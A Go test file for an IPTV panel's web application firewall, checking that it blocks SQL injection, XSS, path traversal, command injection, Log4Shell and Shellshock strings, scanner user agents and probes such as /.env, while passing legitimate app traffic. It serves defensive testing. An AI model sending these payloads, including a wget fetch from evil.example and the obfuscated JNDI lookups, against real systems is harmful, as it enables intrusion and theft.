package main

import (
	"encoding/base64"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"testing"
	"time"
)

func wafTestSettings() Settings {
	return Settings{WafEnabled: true, WafMode: "block", WafBanMinutes: 1, WafSQLi: true, WafXSS: true, WafTraversal: true, WafCmd: true,
		WafScanners: true, WafProbes: true, Waf404Limit: 5, WafDeniedLimit: 5}
}

func wafReq(method, target, ua string, hdr map[string]string, body string) *http.Request {
	r := httptest.NewRequest(method, "http://panel.test"+target, strings.NewReader(body))
	if ua != "" {
		r.Header.Set("User-Agent", ua)
	}
	for k, v := range hdr {
		r.Header.Set(k, v)
	}
	return r
}

func TestWafAttacks(t *testing.T) {
	s := wafTestSettings()
	cases := []struct{ kind, method, target, ua, body string }{
		{"sqli", "GET", "/player_api.php?username=a'%20or%20'1'='1&password=x", "", ""},
		{"sqli", "GET", "/player_api.php?username=x%27%20OR%201%3D1--%20&password=x", "", ""},
		{"sqli", "GET", "/get.php?username=x&password=y&type=m3u_plus%20UNION%20ALL%20SELECT%20password_hash%20FROM%20users", "", ""},
		{"sqli", "GET", "/player_api.php?username=x&action=get_live_streams&category_id=1;DROP%20TABLE%20lines", "", ""},
		{"sqli", "GET", "/xmltv.php?username=1'%20AND%20pg_sleep(5)--&password=x", "", ""},
		{"sqli", "GET", "/portal.php?type=stb&action=handshake&token=1%20union/**/select%201,2", "", ""},
		{"sqli", "GET", "/api/info?x=SELECT%20*%20FROM%20information_schema.tables", "", ""},
		{"sqli", "POST", "/api/auth/login", "Mozilla/5.0", `{"username":"admin' --","password":"x"}`},
		{"sqli", "GET", "/player_api.php?username=x&password=y&id=1%2527%2520or%25201%253D1", "", ""}, // double encoded
		{"xss", "GET", "/player_api.php?username=<script>alert(1)</script>", "", ""},
		{"xss", "GET", "/?q=%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E", "", ""},
		{"xss", "GET", "/enigma2.php?username=x&redirect=javascript:alert(1)", "", ""},
		{"traversal", "GET", "/assets/../../../../etc/passwd", "", ""},
		{"traversal", "GET", "/c/..%2f..%2f..%2fetc%2fpasswd", "", ""},
		{"traversal", "GET", "/xmltv.php?file=/proc/self/environ", "", ""},
		{"traversal", "GET", "/get.php?username=x&f=php://filter/resource=index", "", ""},
		{"traversal", "GET", "/nexvideo/offline.ts%00.html", "", ""},
		{"cmd", "GET", "/player_api.php?username=x;wget%20http://evil.example/s", "", ""},
		{"cmd", "GET", "/get.php?username=$(whoami)&password=x", "", ""},
		{"cmd", "GET", "/", "${jndi:ldap://evil.example/a}", ""},
		{"cmd", "GET", "/", "() { :; }; /bin/bash -c 'id'", ""},
		{"cmd", "GET", "/player_api.php?username={{7*7}}", "", ""},
		{"scanner", "GET", "/", "sqlmap/1.7.2#stable (https://sqlmap.org)", ""},
		{"scanner", "GET", "/player_api.php", "Mozilla/5.00 (Nikto/2.1.6) (Evasions:None)", ""},
		{"scanner", "GET", "/", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", ""},
		{"probe", "GET", "/.env", "", ""},
		{"probe", "GET", "/.git/config", "", ""},
		{"probe", "GET", "/wp-login.php", "", ""},
		{"probe", "GET", "/phpmyadmin/index.php", "", ""},
		{"probe", "GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "", ""},
		{"probe", "GET", "/db_backup.sql", "", ""},
		{"probe", "GET", "/config/database.yml", "", ""},
		{"probe", "GET", "/cgi-bin/luci", "", ""},
	}
	for _, c := range cases {
		r := wafReq(c.method, c.target, c.ua, nil, c.body)
		if r.Method == "POST" {
			r.Header.Set("Content-Type", "application/json")
		}
		kind, rule, _ := wafInspect(r, s)
		if kind != c.kind {
			t.Errorf("%s %s (ua %q): got %q/%q, want %q", c.method, c.target, c.ua, kind, rule, c.kind)
		}
	}
}

// real traffic of apps, boxes and the admin panel must never be touched
func TestWafLegit(t *testing.T) {
	s := wafTestSettings()
	mag := "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3"
	auth := map[string]string{"Authorization": "Bearer abcdef0123456789"}
	cases := []struct {
		method, target, ua string
		hdr                map[string]string
		body               string
	}{
		{"GET", "/player_api.php?username=jean.tremblay&password=Pa$$w0rd!&action=get_live_streams&category_id=12", "IPTVSmartersPro", nil, ""},
		{"GET", "/player_api.php?username=user&password=o'neil-2024&action=get_short_epg&stream_id=55&limit=4", "okhttp/4.9.0", nil, ""},
		{"GET", "/player_api.php?username=u&password=p%26q%3Dr%23s&action=get_vod_info&vod_id=9", "TiviMate/4.7.0 (Android 11)", nil, ""},
		{"GET", "/get.php?username=x&password=y&type=m3u_plus&output=ts", "VLC/3.0.20 LibVLC/3.0.20", nil, ""},
		{"GET", "/xmltv.php?username=x&password=y", "Kodi/20.2 (Linux; Android 11.0; SHIELD Android TV Build/RQ1A.210105.003) Android/11.0.0 Sys_CPU/aarch64 App_Bitness/64 Version/20.2-(20.2.0)-Git:20230629-5f418d0b13", nil, ""},
		{"GET", "/live/jean/s3cr3t;pass/123.ts", "ExoPlayerLib/2.18.1", nil, ""},
		{"GET", "/live/a/b/123.m3u8", "AppleCoreMedia/1.0.0.21A329 (iPhone; U; CPU OS 17_0 like Mac OS X; en_us)", nil, ""},
		{"GET", "/movie/user/pa--ss/4567.mkv", "Lavf/60.3.100", nil, ""},
		{"GET", "/series/user/pass/890.mp4", "Dalvik/2.1.0 (Linux; U; Android 12; SM-T500 Build/SP1A.210812.016)", nil, ""},
		{"GET", "/backup/secret/12.ts", "VLC/3.0.20", nil, ""}, // line named "backup": a stream URL, never a probe
		{"GET", "/vendor/x/77.m3u8", "VLC/3.0.20", nil, ""},
		{"GET", "/timeshift/user/pass/60/2024-05-01:20-00/12.ts", "IPTVSmarters", nil, ""},
		{"GET", "/streaming/timeshift.php?username=u&password=p&stream=12&start=2024-05-01:20-00&duration=60", "IPTVSmarters", nil, ""},
		{"GET", "/hls/abcDEF123token/seg-42.ts", "AppleCoreMedia/1.0", nil, ""},
		{"GET", "/portal.php?type=stb&action=handshake&token=&JsHttpRequest=1-xml", mag, nil, ""},
		{"GET", "/stalker_portal/server/load.php?type=stb&action=get_profile&hd=1&ver=ImageDescription:%200.2.18-r23-250;%20ImageDate:%20Thu%20Sep%2013%2011:31:16%20EEST%202018;%20PORTAL%20version:%205.6.2;%20API%20Version:%20JS%20API%20version:%20343;%20STB%20API%20version:%20146;%20Player%20Engine%20version:%200x58c&num_banks=2&sn=0123456789ABC&stb_type=MAG250&client_type=STB&image_version=218&video_out=hdmi&device_id=&device_id2=&signature=&auth_second_step=1&hw_version=1.7-BD-00&not_valid_token=0&metrics=%7B%22mac%22%3A%2200%3A1A%3A79%3A00%3A00%3A00%22%2C%22sn%22%3A%220123456789ABC%22%2C%22type%22%3A%22STB%22%2C%22model%22%3A%22MAG250%22%7D&hw_version_2=abc&timestamp=1700000000&api_signature=262&prehash=0&JsHttpRequest=1-xml", mag, nil, ""},
		{"GET", "/c/portal.php?type=itv&action=create_link&cmd=ffrt%20http://localhost/ch/123_&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml", mag, nil, ""},
		{"GET", "/c/portal.php?type=itv&action=get_ordered_list&genre=*&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml", mag, nil, ""},
		{"GET", "/c/xpcom.common.js", mag, nil, ""},
		{"GET", "/enigma2.php?username=u&password=p&type=get_live_categories", "Enigma2 HbbTV/1.1.1 (+PVR+RTSP+DL;Sonic;TV44;1.32.455;2.002) Bee/3.5", nil, ""},
		{"GET", "/xplugin.php?username=u&password=p", "Python-urllib/3.11", nil, ""},
		{"GET", "/", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", nil, ""},
		{"GET", "/assets/index-B3x9.js", "Mozilla/5.0", nil, ""},
		{"GET", "/lines?open=12", "Mozilla/5.0", nil, ""},
		{"GET", "/AbCode123/", "Mozilla/5.0", nil, ""},
		{"POST", "/api/auth/login", "Mozilla/5.0", nil, `{"username":"admin","password":"x' or '1'='1 <script>","access_code":"AbCode123"}`},
		{"GET", "/api/admin/streams?q=Rock%20'n'%20Roll%20or%20Jazz%3D1&page=1&per_page=50", "Mozilla/5.0", auth, ""},
		{"GET", "/api/admin/watch_folders/browse?path=/home/movies/../tv", "Mozilla/5.0", auth, ""},
		{"POST", "/api/admin/streams", "Mozilla/5.0", auth, `{"name":"<b>Test</b> ; DROP TABLE x","sources":["file:///home/x.ts"]}`},
		{"GET", "/api/info", "Mozilla/5.0", nil, ""},
		{"GET", "/favicon.svg", "Mozilla/5.0", nil, ""},
		{"GET", "/nexvideo/offline.ts", "VLC", nil, ""},
		{"GET", "/subtitle/u/p/movie/12/fr.vtt", "ExoPlayer", nil, ""},
		{"GET", "/hlsd/tok123/v1/seg-5.m4s", "AppleCoreMedia", nil, ""},
		{"GET", "/.well-known/acme-challenge/abcDEF-123_x", "Let's Encrypt validation server", nil, ""},
	}
	for _, c := range cases {
		r := wafReq(c.method, c.target, c.ua, c.hdr, c.body)
		if kind, rule, m := wafInspect(r, s); kind != "" {
			t.Errorf("%s %s (ua %q): flagged %s/%s on %q", c.method, c.target, c.ua, kind, rule, m)
		}
	}
}

// the login body is still readable by the panel after the check
func TestWafLoginBodyKept(t *testing.T) {
	r := wafReq("POST", "/api/auth/login", "Mozilla/5.0", nil, `{"username":"admin","password":"secret"}`)
	wafInspect(r, wafTestSettings())
	b := make([]byte, 100)
	n, _ := r.Body.Read(b)
	if string(b[:n]) != `{"username":"admin","password":"secret"}` {
		t.Fatalf("body after the check = %q", b[:n])
	}
}

func TestWafPathMasksSecrets(t *testing.T) {
	for in, want := range map[string]string{
		"/live/jean/s3cret/12.ts":                         "/live/jean/***/12.ts",
		"/jean/s3cret/12.ts":                              "/jean/***/12.ts",
		"/hls/tok3n/seg.ts":                               "/hls/***/seg.ts",
		"/player_api.php?username=jean&password=s3cret":   "/player_api.php?password=%2A%2A%2A&username=jean",
		"/movie/jean/s3cret/9.mkv":                        "/movie/jean/***/9.mkv",
		"/timeshift/jean/s3cret/60/2024-05-01:20-00/1.ts": "/timeshift/jean/***/60/2024-05-01:20-00/1.ts",
		// XUI.one probe: base64 of the stream path, decoded then masked (std and URL-safe alphabets)
		"/probe/L2xpdmUvamVhbi9zM2NyZXQvMTIudHM=": "/probe/[/live/jean/***/12.ts]",
		"/probe/L2xpdmUvamVhbi9zM2NyZXQvMTIudHM":  "/probe/[/live/jean/***/12.ts]",
		"/probe/L2plYW4vczNjcmV0LzEyLnRz":         "/probe/[/jean/***/12.ts]",
		"/probe/not-base64!!":                     "/probe/***",
		"/probe/L3Byb2JlL0wyeHBkbVV2":             "/probe/***",
	} {
		if got := wafPath(wafReq("GET", in, "", nil, "")); got != want {
			t.Errorf("wafPath(%s) = %s, want %s", in, got, want)
		}
	}
}

// block mode: the attack is refused and the IP banned; the next harmless request of that IP is refused too;
// a trusted IP is never touched; log mode only reports
func TestWafStopAndBan(t *testing.T) {
	setMu.Lock()
	old := set
	set = wafTestSettings()
	set.WafTrusted = "10.9.0.0/16\n203.0.113.7"
	setMu.Unlock()
	defer func() { setMu.Lock(); set = old; setMu.Unlock() }()
	defer func() { repMu.Lock(); delete(bans, "198.51.100.20"); delete(bans, "198.51.100.21"); repMu.Unlock() }()

	w := httptest.NewRecorder()
	if !wafStop(w, wafReq("GET", "/.env", "", nil, ""), "198.51.100.20") || w.Code != 403 {
		t.Fatalf("probe not refused: %d", w.Code)
	}
	if !isBanned("198.51.100.20") {
		t.Fatal("attacker not banned")
	}
	w = httptest.NewRecorder()
	if !wafStop(w, wafReq("GET", "/api/info", "", nil, ""), "198.51.100.20") || w.Code != 403 {
		t.Fatal("banned IP reached the panel")
	}
	if !wafStop(httptest.NewRecorder(), wafReq("GET", "/internal/settings", "", nil, ""), "198.51.100.20") {
		t.Fatal("a banned IP (never one of your servers) still reached the internal API")
	}
	for _, ip := range []string{"10.9.4.4", "203.0.113.7", "127.0.0.1"} {
		if wafStop(httptest.NewRecorder(), wafReq("GET", "/.env", "sqlmap/1.7", nil, ""), ip) || isBanned(ip) {
			t.Fatalf("trusted %s touched", ip)
		}
	}
	setMu.Lock()
	set.WafMode = "log"
	setMu.Unlock()
	if wafStop(httptest.NewRecorder(), wafReq("GET", "/.env", "", nil, ""), "198.51.100.21") || isBanned("198.51.100.21") {
		t.Fatal("log mode blocked")
	}
	secMu.Lock()
	n := 0
	for k := range secAgg {
		if strings.HasPrefix(k, "198.51.100.2") {
			n++
		}
	}
	secMu.Unlock()
	if n < 3 {
		t.Fatalf("events reported: %d, want probe banned + banned_ip blocked + probe logged", n)
	}
}

// scanners: 404 bursts and refused API calls ban the IP once the limit is reached
func TestWafCounters(t *testing.T) {
	setMu.Lock()
	old := set
	set = wafTestSettings()
	setMu.Unlock()
	defer func() { setMu.Lock(); set = old; setMu.Unlock() }()
	defer func() {
		repMu.Lock()
		for _, ip := range []string{"198.51.100.30", "198.51.100.31", "198.51.100.33", "198.51.100.34", "198.51.100.35"} {
			delete(bans, ip)
		}
		repMu.Unlock()
	}()
	miss := func(ip, path string) {
		ow := &outWriter{ResponseWriter: httptest.NewRecorder()}
		ow.WriteHeader(404)
		wafAfter(ow, wafReq("GET", path, "", nil, ""), ip, strings.Split(strings.Trim(path, "/"), "/"))
	}
	for i := 0; i < 20; i++ {
		miss("198.51.100.33", "/nothing")
		miss("198.51.100.34", "/logos/"+strconv.Itoa(i)+".png")
		miss("198.51.100.34", "/assets/app"+strconv.Itoa(i)+".js")
	}
	if isBanned("198.51.100.33") || isBanned("198.51.100.34") {
		t.Fatal("the same missing page asked again, or missing logos / scripts, counted as a page scan")
	}
	for i := 0; i < 5; i++ {
		if isBanned("198.51.100.30") {
			t.Fatalf("404 scanner banned after %d pages", i)
		}
		miss("198.51.100.30", "/nothing"+strconv.Itoa(i))
	}
	if !isBanned("198.51.100.30") {
		t.Fatal("404 scanner not banned")
	}
	for i := 0; i < 10; i++ {
		ow := &outWriter{ResponseWriter: httptest.NewRecorder()}
		ow.WriteHeader(404)
		wafAfter(ow, wafReq("GET", "/live/u/p/999.ts", "", nil, ""), "198.51.100.32", []string{"live", "u", "p", "999.ts"})
	}
	if isBanned("198.51.100.32") {
		t.Fatal("missing channels counted as a page scan")
	}
	// a restreamer's XUI.one server probing its sources: /probe/<base64 stream path>, each one different, never a scan
	for i := 0; i < 20; i++ {
		miss("198.51.100.35", "/probe/"+base64.StdEncoding.EncodeToString([]byte("/live/u/p/"+strconv.Itoa(5000+i)+".ts")))
	}
	if isBanned("198.51.100.35") {
		t.Fatal("XUI.one /probe/ calls counted as a page scan")
	}
	for i := 0; i < 4; i++ {
		ow := &outWriter{ResponseWriter: httptest.NewRecorder()}
		ow.WriteHeader(401)
		wafAfter(ow, wafReq("GET", "/api/admin/lines", "", nil, ""), "198.51.100.31", []string{"api", "admin", "lines"})
	}
	if isBanned("198.51.100.31") {
		t.Fatal("banned before the limit")
	}
	ow := &outWriter{ResponseWriter: httptest.NewRecorder()}
	ow.WriteHeader(401)
	wafAfter(ow, wafReq("GET", "/api/admin/lines", "", nil, ""), "198.51.100.31", []string{"api", "admin", "lines"})
	if !isBanned("198.51.100.31") {
		t.Fatal("token guessing not banned at the limit")
	}
}

// the panel's protection settings reach the engine (applySettings copies field by field)
func TestWafSettingsApplied(t *testing.T) {
	setMu.Lock()
	old := set
	setMu.Unlock()
	defer func() { setMu.Lock(); set = old; setMu.Unlock() }()
	in := wafTestSettings()
	in.WafBanMinutes, in.Waf404Limit, in.WafDeniedLimit, in.WafTrusted, in.WafSoft = 7, 41, 31, "203.0.113.0/24", "198.51.100.9"
	in.WafPermAttacks, in.WafPermLogins = 2, 4
	applySettings(in)
	s := cfg()
	if !s.WafEnabled || s.WafMode != "block" || s.WafBanMinutes != 7 || !s.WafSQLi || !s.WafXSS || !s.WafTraversal || !s.WafCmd ||
		!s.WafScanners || !s.WafProbes || s.Waf404Limit != 41 || s.WafDeniedLimit != 31 || s.WafTrusted != "203.0.113.0/24" || s.WafSoft != "198.51.100.9" ||
		s.WafPermAttacks != 2 || s.WafPermLogins != 4 {
		t.Fatalf("settings not applied: %+v", s)
	}
}

// log4shell / shellshock in any header; ordinary headers (cookies, tokens, accept lists) never trip it
func TestWafAnyHeader(t *testing.T) {
	s := wafTestSettings()
	for _, h := range [][2]string{{"X-Api-Version", "${jndi:ldap://evil.example/a}"}, {"X-Forwarded-For", "${${lower:j}ndi:rmi://x/y}"},
		{"Cookie", "a=${jndi:dns://x}"}, {"X-Custom", "() { :; }; /bin/bash -c id"}} {
		if kind, _, _ := wafInspect(wafReq("GET", "/api/info", "Mozilla/5.0", map[string]string{h[0]: h[1]}, ""), s); kind != "cmd" {
			t.Errorf("%s: %q not caught (%q)", h[0], h[1], kind)
		}
	}
	for _, h := range [][2]string{{"Cookie", "np_session=eyJhbGciOiJIUzI1NiJ9.e30.x; theme=${dark}"}, {"Accept", "*/*; q=0.8"},
		{"Authorization", "Bearer abc$def{ghi}"}, {"If-None-Match", `W/"5f-1a2b"`}, {"X-Requested-With", "com.nst.iptvsmarterstvbox"}} {
		if kind, rule, _ := wafInspect(wafReq("GET", "/player_api.php?username=u&password=p", "IPTVSmartersPro", map[string]string{h[0]: h[1]}, ""), s); kind != "" {
			t.Errorf("%s: %q flagged %s/%s", h[0], h[1], kind, rule)
		}
	}
}

// line passwords (any character allowed by the panel) never trip a rule; a session header does not skip the checks
func TestWafLinePasswordAndAuthHeader(t *testing.T) {
	s := wafTestSettings()
	for _, target := range []string{"/player_api.php?username=u&password=Pa%27%232024", "/live/u/Pa'%232024/1.ts", "/u/Pa'--x/1.ts",
		"/movie/u/x'or'1/5.mkv", "/get.php?username=u&password=a'%20or%201=1--&type=m3u_plus"} {
		if kind, rule, _ := wafInspect(wafReq("GET", target, "IPTVSmartersPro", nil, ""), s); kind != "" {
			t.Errorf("%s flagged %s/%s", target, kind, rule)
		}
	}
	if kind, _, _ := wafInspect(wafReq("GET", "/player_api.php?username=x%27%20union%20select%201--&password=ok", "IPTVSmartersPro", nil, ""), s); kind != "sqli" {
		t.Error("username injection missed")
	}
	if kind, _, _ := wafInspect(wafReq("POST", "/api/auth/login", "Mozilla/5.0", map[string]string{"Authorization": "Bearer abc"}, `{"username":"admin' OR 1=1--","password":"x"}`), s); kind != "sqli" {
		t.Error("login injection skipped because of an Authorization header")
	}
	if kind, _, _ := wafInspect(wafReq("GET", "/api/admin/lines?sort=1%20union%20select%20password_hash%20from%20users", "Mozilla/5.0", map[string]string{"Authorization": "Bearer abc"}, ""), s); kind != "sqli" {
		t.Error("admin API query injection skipped because of an Authorization header")
	}
}

// findings of the independent test run: broken query escapes, nested log4shell, event handlers in the user agent
func TestWafEvasions(t *testing.T) {
	s := wafTestSettings()
	for _, c := range []struct {
		target, ua string
		hdr        map[string]string
	}{
		{"/player_api.php?username=x%27%20union%20select%201--&password=y&z=%zz", "IPTVSmartersPro", nil},
		{"/player_api.php?username=x%27%20union%20select%201--;password=y", "IPTVSmartersPro", nil},
		{"/api/info", "Mozilla/5.0", map[string]string{"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}"}},
		{"/api/info", "Mozilla/5.0", map[string]string{"X-Api-Version": "${${env:NaN:-j}ndi${env:NaN:-:}ldap://x/a}"}},
		{"/api/info", "<img src=x onerror=alert(1)>", nil},
	} {
		if kind, _, _ := wafInspect(wafReq("GET", c.target, c.ua, c.hdr, ""), s); kind == "" {
			t.Errorf("missed: %s ua=%q hdr=%v", c.target, c.ua, c.hdr)
		}
	}
	// a password with a raw % (apps that do not encode it) still passes, and is still never inspected
	if kind, rule, _ := wafInspect(wafReq("GET", "/player_api.php?username=u&password=50%off'--", "IPTVSmartersPro", nil, ""), s); kind != "" {
		t.Errorf("raw %% password flagged %s/%s", kind, rule)
	}
	if got := lenientUnescape("a%27b%zz+c%2"); got != "a'b%zz c%2" {
		t.Errorf("lenientUnescape = %q", got)
	}
}

// only forged sessions (401) count for the API; internal calls with a wrong key (401/403) count too
func TestWafDeniedCounting(t *testing.T) {
	setMu.Lock()
	old := set
	set.WafEnabled, set.WafMode, set.WafDeniedLimit, set.WafBanMinutes = true, "block", 3, 5
	setMu.Unlock()
	defer func() { setMu.Lock(); set = old; setMu.Unlock() }()
	hit := func(ip, path string, code int) {
		ow := &outWriter{ResponseWriter: httptest.NewRecorder()}
		ow.WriteHeader(code)
		wafAfter(ow, wafReq("GET", path, "", nil, ""), ip, strings.Split(strings.Trim(path, "/"), "/"))
	}
	for i := 0; i < 5; i++ {
		hit("198.51.100.41", "/api/admin/servers", 403)
	}
	if isBanned("198.51.100.41") {
		t.Fatal("an admin lacking a permission was banned")
	}
	for i := 0; i < 3; i++ {
		hit("198.51.100.42", "/internal/settings", 403)
	}
	if !isBanned("198.51.100.42") {
		t.Fatal("internal key guessing not banned")
	}
}

// an IP an admin signed in from: attacks are logged, never blocked; an existing ban does not lock it out
func TestWafAdminIPSoft(t *testing.T) {
	setMu.Lock()
	old := set
	set = wafTestSettings()
	set.WafSoft = "198.51.100.60"
	setMu.Unlock()
	defer func() { setMu.Lock(); set = old; setMu.Unlock() }()
	if wafStop(httptest.NewRecorder(), wafReq("GET", "/.env", "Mozilla/5.0", nil, ""), "198.51.100.60") || isBanned("198.51.100.60") {
		t.Fatal("admin IP blocked or banned")
	}
	secMu.Lock()
	logged := secAgg["198.51.100.60|probe|logged"] != nil
	secMu.Unlock()
	if !logged {
		t.Fatal("attack from an admin IP not logged")
	}
	wafBan("198.51.100.60", "probe", cfg())
	if wafStop(httptest.NewRecorder(), wafReq("GET", "/api/info", "Mozilla/5.0", nil, ""), "198.51.100.60") {
		t.Fatal("a banned admin IP was locked out of the panel")
	}
	if !wafStop(httptest.NewRecorder(), wafReq("GET", "/.env", "Mozilla/5.0", nil, ""), "198.51.100.61") {
		t.Fatal("other IPs not blocked any more")
	}
}

func wafClear(ips ...string) {
	repMu.Lock()
	for _, ip := range ips {
		delete(bans, ip)
		delete(banWhy, ip)
	}
	repMu.Unlock()
	for _, ip := range ips {
		wafForget(ip)
	}
}

func wafSetFor(t *testing.T) {
	setMu.Lock()
	old := set
	set = wafTestSettings()
	set.WafBanMinutes, set.WafPermAttacks, set.WafPermLogins = 5, 1, 5
	setMu.Unlock()
	t.Cleanup(func() { setMu.Lock(); set = old; setMu.Unlock() })
	wafTestLines(t)
	oldCheck := loginCheck
	loginCheck = func(kind, a, b string) bool { return kind == "mac" && a == "00:1a:79:aa:bb:cc" }
	t.Cleanup(func() { loginCheck = oldCheck })
}

func banExp(ip string) int64 {
	repMu.RLock()
	defer repMu.RUnlock()
	return bans[ip]
}

// first attack: blocked 5 min; the same request retried (an app) or ordinary requests: only refused; a new attack: permanent
func TestWafTempThenPermanent(t *testing.T) {
	wafSetFor(t)
	ip := "198.51.100.70"
	defer wafClear(ip)
	atk := "/player_api.php?username=a'%20or%20'1'='1&password=x"
	now := time.Now().Unix()
	if !wafStop(httptest.NewRecorder(), wafReq("GET", atk, "", nil, ""), ip) {
		t.Fatal("attack not refused")
	}
	if e := banExp(ip); e >= permBan || e < now+295 || e > now+301 {
		t.Fatalf("first block is not 5 minutes: %d s", e-now)
	}
	for _, u := range []string{atk, atk + "&_=1712345", "/player_api.php?username=u&password=p", "/live/u/p/1.ts", "/api/info"} {
		w := httptest.NewRecorder()
		if !wafStop(w, wafReq("GET", u, "", nil, ""), ip) || w.Code != 403 {
			t.Fatalf("blocked IP served: %s", u)
		}
	}
	if banExp(ip) >= permBan {
		t.Fatal("a retried request or an ordinary one made the ban permanent")
	}
	if !wafStop(httptest.NewRecorder(), wafReq("GET", "/.git/config", "", nil, ""), ip) || banExp(ip) != permBan {
		t.Fatal("a new attack while blocked did not ban permanently")
	}
	secMu.Lock()
	ev := secAgg[ip+"|probe|permanent"]
	secMu.Unlock()
	if ev == nil {
		t.Fatal("permanent ban not reported")
	}
	repMu.Lock()
	bans[ip] = time.Now().Unix() + 300 // the panel's temporary ban arriving late never shortens it
	repMu.Unlock()
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.70","ttl":300,"why":"sqli"}`))
	repMu.Lock()
	bans[ip] = permBan
	repMu.Unlock()
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.70","ttl":300,"why":"sqli"}`))
	if banExp(ip) != permBan {
		t.Fatal("temporary ban shortened a permanent one")
	}
	handleMsg([]byte(`{"t":"unban","ip":"198.51.100.70"}`))
	if isBanned(ip) || wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=u&password=p", "", nil, ""), ip) {
		t.Fatal("unban did not restore access")
	}
}

// with waf_perm_attacks = 3 a single new attack only adds to the count
func TestWafPermAttacksThreshold(t *testing.T) {
	wafSetFor(t)
	setMu.Lock()
	set.WafPermAttacks = 3
	setMu.Unlock()
	ip := "198.51.100.71"
	defer wafClear(ip)
	for i, u := range []string{"/.env", "/wp-login.php", "/phpmyadmin/", "/.git/HEAD"} {
		wafStop(httptest.NewRecorder(), wafReq("GET", u, "", nil, ""), ip)
		if perm := banExp(ip) == permBan; perm != (i == 3) {
			t.Fatalf("after %d attack(s) permanent=%v", i+1, perm)
		}
	}
	setMu.Lock()
	set.WafPermAttacks = 0
	setMu.Unlock()
	ip2 := "198.51.100.72"
	defer wafClear(ip2)
	for _, u := range []string{"/.env", "/wp-login.php", "/phpmyadmin/", "/.git/HEAD", "/.aws/credentials"} {
		wafStop(httptest.NewRecorder(), wafReq("GET", u, "", nil, ""), ip2)
	}
	if !isBanned(ip2) || banExp(ip2) == permBan {
		t.Fatal("0 = never permanent")
	}
}

// brute force block: 5 different wrong logins within 30 s while blocked = permanent; the same login retried never counts
func TestWafBruteThenPermanent(t *testing.T) {
	wafSetFor(t)
	ip := "198.51.100.73"
	defer wafClear(ip)
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.73","ttl":300,"why":"bruteforce"}`))
	for i := 0; i < 10; i++ {
		wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=bob&password=old", "IPTVSmarters", nil, ""), ip)
		wafStop(httptest.NewRecorder(), wafReq("GET", "/live/bob/old/12.ts", "IPTVSmarters", nil, ""), ip)
	}
	if banExp(ip) >= permBan {
		t.Fatal("an app retrying its old password was banned permanently")
	}
	r := wafReq("POST", "/player_api.php", "okhttp", map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, "username=alice&password=1234")
	wafStop(httptest.NewRecorder(), r, ip)
	wafStop(httptest.NewRecorder(), wafReq("GET", "/portal.php?type=stb&action=handshake", "MAG250", map[string]string{"Cookie": "mac=00%3A1A%3A79%3A00%3A00%3A01; stb_lang=en"}, ""), ip)
	wafStop(httptest.NewRecorder(), wafReq("GET", "/live/carol/x1/3.ts", "VLC", nil, ""), ip)
	if banExp(ip) >= permBan {
		t.Fatal("permanent after 4 different logins")
	}
	wafStop(httptest.NewRecorder(), wafReq("GET", "/xmltv.php?username=dave&password=x2", "VLC", nil, ""), ip)
	if banExp(ip) != permBan {
		t.Fatal("5 different logins within 30 s while blocked did not ban permanently")
	}
	secMu.Lock()
	ev := secAgg[ip+"|bruteforce|permanent"]
	secMu.Unlock()
	if ev == nil || strings.Contains(ev.Path+ev.Detail, "1234") {
		t.Fatalf("permanent brute force not reported, or the password leaked: %+v", ev)
	}
}

// MAC brute force on the MAG portal: each new MAC is a new login
func TestWafMacBrute(t *testing.T) {
	wafSetFor(t)
	ip := "198.51.100.74"
	defer wafClear(ip)
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.74","ttl":300,"why":"bruteforce"}`))
	for _, m := range []string{"00:1A:79:00:00:10", "00:1A:79:00:00:11", "00:1A:79:00:00:12", "00:1A:79:00:00:13", "00:1A:79:00:00:14"} {
		wafStop(httptest.NewRecorder(), wafReq("GET", "/stalker_portal/server/load.php?type=stb&action=handshake&mac="+m, "MAG254", nil, ""), ip)
	}
	if banExp(ip) != permBan {
		t.Fatal("MAC brute force while blocked not banned permanently")
	}
}

// slow retyping (a person) never turns permanent, nor do logins after a block for repeated wrong logins, page scans or an admin's ban
func TestWafNoLoginEscalation(t *testing.T) {
	wafSetFor(t)
	ip := "198.51.100.75"
	defer wafClear(ip)
	handleMsg([]byte(`{"t":"ban","ip":"198.51.100.75","ttl":300,"why":"bruteforce"}`))
	wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=bob&password=a1", "", nil, ""), ip)
	wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=bob&password=a2", "", nil, ""), ip)
	secMu.Lock()
	for i := range banTr[ip].logins {
		banTr[ip].logins[i] -= 31 // typed more than 30 s ago
	}
	secMu.Unlock()
	wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=bob&password=a3", "", nil, ""), ip)
	if banExp(ip) >= permBan {
		t.Fatal("slow retyping banned permanently")
	}
	for i, why := range []string{"auth_flood", "flood404", "denied", "manual"} {
		ip := "198.51.100.8" + strconv.Itoa(i)
		defer wafClear(ip)
		handleMsg([]byte(`{"t":"ban","ip":"` + ip + `","ttl":300,"why":"` + why + `"}`))
		for n := 0; n < 6; n++ {
			wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=u"+strconv.Itoa(n)+"&password=p", "", nil, ""), ip)
		}
		if banExp(ip) >= permBan {
			t.Fatalf("logins after a %s block banned permanently", why)
		}
		wafStop(httptest.NewRecorder(), wafReq("GET", "/player_api.php?username=x%27%20OR%201%3D1--%20&password=x", "", nil, ""), ip)
